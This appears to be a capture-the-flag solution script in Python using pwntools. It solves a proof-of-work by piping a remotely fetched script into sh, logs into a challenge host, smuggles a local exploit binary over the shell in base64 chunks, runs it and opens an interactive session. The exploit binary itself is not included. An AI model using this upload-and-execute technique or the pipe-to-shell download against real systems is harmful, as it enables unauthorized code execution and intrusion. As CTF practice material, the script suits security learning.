#!/usr/bin/env python3
from pwn import *
import subprocess
import gzip
import base64

context.log_level = 'info'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    result = subprocess.run(
        ["sh", "-c", f"curl -sSfL https://pwn.red/pow | sh -s {challenge}"],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout.strip()

# Read and compress exploit
with open("mini", "rb") as f:
    exploit_data = f.read()

compressed = gzip.compress(exploit_data, compresslevel=9)
encoded = base64.b64encode(compressed).decode()
log.info(f"Exploit: {len(exploit_data)} bytes, compressed: {len(compressed)}, encoded: {len(encoded)}")

# Connect
io = remote(HOST, PORT)

# Handle PoW
io.recvuntil(b"sh -s ")
challenge = io.recvuntil(b"\n").decode().strip()
log.info(f"PoW challenge: {challenge}")
io.recvuntil(b"solution: ")

solution = solve_pow(challenge)
log.info(f"PoW solution: {solution[:50]}...")
io.sendline(solution.encode())

# Wait for login
io.recvuntil(b"login: ", timeout=120)
log.info("Got login prompt")

io.sendline(b"ctf")
sleep(1)
io.recvuntil(b"$ ")
log.info("Logged in as ctf")

# Transfer using printf in chunks
io.sendline(b"cd /tmp")
io.recvuntil(b"$ ")

# Create file
io.sendline(b"> /tmp/exp.b64")
io.recvuntil(b"$ ")

# Transfer using multiple echo commands with append
chunk_size = 800
chunks = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]
log.info(f"Transferring {len(chunks)} chunks...")

for i, chunk in enumerate(chunks):
    io.sendline(f"printf '%s' '{chunk}' >> /tmp/exp.b64".encode())
    # Don't wait for prompt on every line for speed
    if i % 100 == 0:
        io.recvuntil(b"$ ", timeout=30)
        log.info(f"Sent chunk {i}/{len(chunks)}")

io.recvuntil(b"$ ", timeout=60)
log.info("Transfer complete")

# Verify
io.sendline(b"wc -c /tmp/exp.b64")
io.recvuntil(b"$ ")

# Decode
log.info("Decoding...")
io.sendline(b"base64 -d /tmp/exp.b64 > /tmp/exp.gz")
io.recvuntil(b"$ ")

io.sendline(b"gunzip -c /tmp/exp.gz > /tmp/exploit && chmod +x /tmp/exploit")
io.recvuntil(b"$ ")

io.sendline(b"ls -la /tmp/exploit")
result = io.recvuntil(b"$ ")
log.info(result.decode())

# Run exploit
log.info("Running exploit...")
io.sendline(b"/tmp/exploit")

# Collect output
try:
    for _ in range(20):
        line = io.recvline(timeout=5)
        print(line.decode(errors='ignore'), end='')
except:
    pass

io.interactive()
